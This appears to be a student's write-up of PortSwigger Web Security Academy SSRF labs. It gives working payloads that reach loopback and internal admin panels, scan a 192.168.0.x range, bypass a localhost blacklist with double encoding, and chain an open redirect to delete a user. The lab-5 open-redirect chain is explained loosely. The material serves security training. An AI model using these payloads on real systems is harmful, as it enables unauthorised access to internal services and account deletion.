# SSRF - PortSwigger Web Security Academy

![SSRF](images/overview/ssrf.png)

﷽

## Concept

Server-Side Request Forgery (SSRF) allows inducing the server to make HTTP requests to internal/external resources. Server acts as proxy. Can access internal services (`localhost`, `192.168.x.x`, cloud metadata `169.254.169.254`), port scan, read files via `file://`, exfiltrate data. Blind or non-blind. Prevention: validate/whitelist URLs, disable unused schemes (`file://`, `gopher://`, `dict://`), block internal IPs and metadata endpoints.

---

<details>
<summary>1. Basic SSRF against the local server</summary>

**Screenshots:**

![Stock check result](images/01-basic-ssrf-against-local-server/02-stock-check-result.png)
![Intercept stock request](images/01-basic-ssrf-against-local-server/03-intercept-stock-request.png)
![Original stock API request](images/01-basic-ssrf-against-local-server/04-original-stock-api-request.png)
![Test localhost](images/01-basic-ssrf-against-local-server/05-test-localhost.png)
![Localhost request in Burp](images/01-basic-ssrf-against-local-server/06-localhost-request-in-burp.png)
![Show response in browser](images/01-basic-ssrf-against-local-server/07-show-response-in-browser.png)
![Admin access restriction](images/01-basic-ssrf-against-local-server/08-admin-access-restriction.png)
![Direct admin request 401](images/01-basic-ssrf-against-local-server/09-direct-admin-request-401.png)
![SSRF access admin panel](images/01-basic-ssrf-against-local-server/11-ssrf-access-admin-panel.png)
![Admin user list](images/01-basic-ssrf-against-local-server/12-admin-user-list.png)
![Admin response in browser](images/01-basic-ssrf-against-local-server/13-admin-response-in-browser.png)
![Admin panel users](images/01-basic-ssrf-against-local-server/14-admin-panel-users.png)
![Direct admin restriction](images/01-basic-ssrf-against-local-server/15-direct-admin-restriction.png)
![Carlos delete endpoint](images/01-basic-ssrf-against-local-server/16-carlos-delete-endpoint.png)
![Direct delete request 401](images/01-basic-ssrf-against-local-server/17-direct-delete-request-401.png)
![SSRF delete request](images/01-basic-ssrf-against-local-server/18-ssrf-delete-request.png)
![Completed](images/01-basic-ssrf-against-local-server/19-completed.png)

Endpoint: `POST /product/stock` with `stockApi` parameter. Server fetches supplied URL.

**Payloads:**

```http
# Baseline
POST /product/stock HTTP/2
stockApi=http://example.com/

# SSRF to localhost
stockApi=http://localhost/

# Access admin panel (only available via loopback)
stockApi=http://localhost/admin
# Response: 200 OK, admin panel with users (wiener, carlos)

# Delete carlos via SSRF
stockApi=http://localhost/admin/delete?username=carlos
# Response: 302 Found, Location: /admin (carlos deleted)

# Direct access blocked
GET /admin → 401 Unauthorized
GET /admin/delete?username=carlos → 401 Unauthorized
```

Root cause: Server fetches user-supplied `stockApi` URL; loopback access bypasses admin restrictions.

</details>

---

<details>
<summary>2. Basic SSRF against another back-end system</summary>

**Screenshots:**

![Product check stock](images/02-basic-ssrf-against-another-back-end-system/01-product-check-stock.png)
![Intercept post product stock](images/02-basic-ssrf-against-another-back-end-system/02-intercept-post-product-stock.png)
![Repeater original request 200](images/02-basic-ssrf-against-another-back-end-system/03-repeater-original-request-200.png)
![Localhost test 500](images/02-basic-ssrf-against-another-back-end-system/04-localhost-test-500.png)
![Test 192.168.0.1 admin 400](images/02-basic-ssrf-against-another-back-end-system/05-test-192-168-0-1-admin-400.png)
![Intruder scan 192.168.0.x 8080](images/02-basic-ssrf-against-another-back-end-system/06-intruder-scan-192-168-0-x-8080.png)
![Intruder result payload 48 admin panel](images/02-basic-ssrf-against-another-back-end-system/07-intruder-result-payload-48-admin-panel.png)
![Burp show response in browser](images/02-basic-ssrf-against-another-back-end-system/08-burp-show-response-in-browser.png)
![Browser delete request line](images/02-basic-ssrf-against-another-back-end-system/09-browser-delete-request-line.png)
![SSRF delete carlos 302](images/02-basic-ssrf-against-another-back-end-system/10-ssrf-delete-carlos-302.png)
![Completed](images/02-basic-ssrf-against-another-back-end-system/11-completed.png)

Same endpoint. `localhost` returns `500`. Internal admin panel on `192.168.0.x:8080`.

**Payloads:**

```http
# Port scan internal network
stockApi=http://192.168.0.1:8080/admin   # 400
stockApi=http://192.168.0.2:8080/admin   # 500
...
stockApi=http://192.168.0.48:8080/admin  # 200 OK (admin panel)

# Delete carlos
stockApi=http://192.168.0.48:8080/admin/delete?username=carlos
# 302 Found, Location: http://192.168.0.48:8080/admin
```

Intruder payload: `192.168.0.§1-255§:8080/admin` → payload 48 hits admin panel.

Root cause: Server fetches `stockApi`; internal network accessible; no egress filtering.

</details>

---

<details>
<summary>3. Blind SSRF with out-of-band detection</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>4. SSRF with blacklist-based input filter</summary>

**Screenshots:**

![Product check stock](images/04-ssrf-with-blacklist-based-input-filter/01-product-check-stock.png)
![Intercept post product stock](images/04-ssrf-with-blacklist-based-input-filter/02-intercept-post-product-stock.png)
![Repeater original request 200](images/04-ssrf-with-blacklist-based-input-filter/03-repeater-original-request-200.png)
![Localhost blocked 400](images/04-ssrf-with-blacklist-based-input-filter/04-localhost-blocked-400.png)
![Double encode h localhost root](images/04-ssrf-with-blacklist-based-input-filter/05-double-encode-h-localhost-root.png)
![Double encode localhost admin blocked 400](images/04-ssrf-with-blacklist-based-input-filter/06-double-encode-h-admin-blocked-400.png)
![Double encode localhost admin panel](images/04-ssrf-with-blacklist-based-input-filter/07-double-encode-localhost-admin-panel.png)
![Burp show response in browser](images/04-ssrf-with-blacklist-based-input-filter/08-burp-show-response-in-browser.png)
![Direct admin restriction](images/04-ssrf-with-blacklist-based-input-filter/09-direct-admin-restriction.png)
![SSRF delete carlos 302](images/04-ssrf-with-blacklist-based-input-filter/10-ssrf-delete-carlos-302.png)
![Completed](images/04-ssrf-with-blacklist-based-input-filter/11-completed.png)

Blacklist blocks `localhost`. Double URL encoding bypass.

**Payloads:**

```http
# Blocked
stockApi=http://localhost/admin   # 400 Bad Request

# Double encoding bypass
# %2568 → %68 → 'h'
# %2561 → %61 → 'a'
stockApi=http://local%2568ost/%2561dmin
# After 1st decode: http://localhost/admin

# Alternative: IP address
stockApi=http://127.0.0.1/admin
stockApi=http://[::1]/admin
stockApi=http://0/admin

# Delete carlos
stockApi=http://local%2568ost/%2561dmin/delete?username=carlos
# 302 Found, carlos deleted
```

Root cause: Blacklist checks raw input once; double encoding bypasses single decode check.

</details>

---

<details>
<summary>5. SSRF with filter bypass via open redirection vulnerability</summary>

**Screenshots:**

![Product page com tool](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/01-product-page-com-tool.png)
![Burp proxy product request](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/02-burp-proxy-product-request.png)
![Repeater next product redirect 192.168.0.12](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/03-repeater-next-product-redirect-192-168-0-12.png)
![Repeater 192.168.0.12 network unreachable](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/04-repeater-192-168-0-12-network-unreachable.png)
![Repeater next product redirect imoon07 github](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/05-repeater-next-product-redirect-imoon07-github.png)
![Imoon07 github 301 redirect](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/06-imoon07-github-301-redirect.png)
![Product page pest control](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/07-product-page-pest-control.png)
![Burp proxy stock api](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/08-burp-proxy-stock-api.png)
![Repeater stock api imoon07 github](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/09-repeater-stock-api-imoon07-github.png)
![Repeater stock api error](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/10-repeater-stock-api-error.png)
![Repeater ssrf admin panel](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/11-repeater-ssrf-admin-panel.png)
![Burp delete carlos 404](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/12-burp-delete-carlos-404.png)
![Repeater delete carlos success](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/13-repeater-delete-carlos-success.png)
![Final state after SSRF delete carlos](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/14-lab-completed.png)

Open redirect at `/product/nextProduct?currentProductId=1&path=http://imoon07.github.io/`. Server follows redirects.

**Payloads:**

```http
# 192.168.0.12 unreachable
stockApi=http://192.168.0.12/   # Network unreachable

# Open redirect to trusted domain
stockApi=http://<target>/product/nextProduct?currentProductId=1&path=http://imoon07.github.io/
# 301 Moved Permanently → redirects to internal admin panel via SSRF

# Chain: stockApi → open redirect → internal admin
stockApi=http://<target>/product/nextProduct?path=http://imoon07.github.io/
# Follows redirect to internal 192.168.x.x admin panel

# Access admin panel
stockApi=http://<target>/product/nextProduct?path=http://imoon07.github.io/admin
# 200 OK, admin panel

# Delete carlos
stockApi=http://<target>/product/nextProduct?path=http://imoon07.github.io/admin/delete?username=carlos
# 302 Found, carlos deleted
```

Root cause: Open redirect on trusted domain chains with SSRF to reach internal network.

</details>

---

<details>
<summary>6. Blind SSRF with Shellshock exploitation</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>7. SSRF with whitelist-based input filter</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>